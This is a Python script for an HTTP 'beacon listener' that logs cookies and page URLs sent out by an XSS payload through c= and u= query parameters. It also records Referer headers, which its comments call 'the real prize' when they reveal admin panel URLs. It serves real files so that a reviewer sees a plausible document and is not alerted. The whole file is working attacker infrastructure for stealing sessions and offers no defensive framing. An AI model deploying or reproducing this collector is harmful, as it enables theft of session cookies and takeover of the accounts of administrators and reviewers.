#!/usr/bin/env python3
"""Beacon listener: serves REAL files (so a reviewer judges a plausible document) and logs hits.

Usage: python3 beacon_static_server.py <port> <www_dir> [log_path]

  GET /<path> that exists under www_dir -> served with the correct Content-Type
  anything else                          -> 1x1 GIF (still logged)
  query params c= (cookie) and u= (page URL) exfiltrated by an XSS payload are written to the log

Log line: ts ip path UA=... REF=... C=<cookie> U=<page url>
The Referer of a hit on an admin panel is the panel URL itself — that is the real prize.
"""
import datetime
import http.server
import os
import socketserver
import sys
import urllib.parse

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 80
WWW = os.path.abspath(sys.argv[2] if len(sys.argv) > 2 else ".")
LOG = sys.argv[3] if len(sys.argv) > 3 else os.path.join(WWW, "..", "hit.log")

GIF = (b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!"
       b"\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;")
MIME = {
    ".png": "image/png", ".jpg": "image/jpeg", ".jpeg": "image/jpeg",
    ".gif": "image/gif", ".webp": "image/webp", ".svg": "image/svg+xml",
    ".html": "text/html; charset=utf-8", ".js": "application/javascript",
    ".apk": "application/vnd.android.package-archive", ".json": "application/json",
}


class Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *args):  # silence default stderr logging
        pass

    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(parsed.query)
        cookie = (qs.get("c", [""])[0] or qs.get("cookie", [""])[0])[:400]
        page = (qs.get("u", [""])[0] or qs.get("url", [""])[0])[:300]
        line = "%s %s %s UA=%s REF=%s C=%s U=%s\n" % (
            datetime.datetime.utcnow().isoformat(timespec="seconds"),
            self.client_address[0], self.path[:300],
            (self.headers.get("User-Agent") or "")[:120],
            (self.headers.get("Referer") or "")[:300], cookie, page)
        with open(LOG, "a", encoding="utf-8") as fh:
            fh.write(line)

        target = os.path.normpath(os.path.join(WWW, parsed.path.lstrip("/")))
        if target.startswith(WWW + os.sep) and os.path.isfile(target):
            body = open(target, "rb").read()
            ctype = MIME.get(os.path.splitext(target)[1].lower(), "application/octet-stream")
        else:
            body, ctype = GIF, "image/gif"

        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)


if __name__ == "__main__":
    socketserver.ThreadingTCPServer.allow_reuse_address = True
    with socketserver.ThreadingTCPServer(("0.0.0.0", PORT), Handler) as srv:
        print("beacon :%d serving %s -> %s" % (PORT, WWW, LOG), flush=True)
        srv.serve_forever()
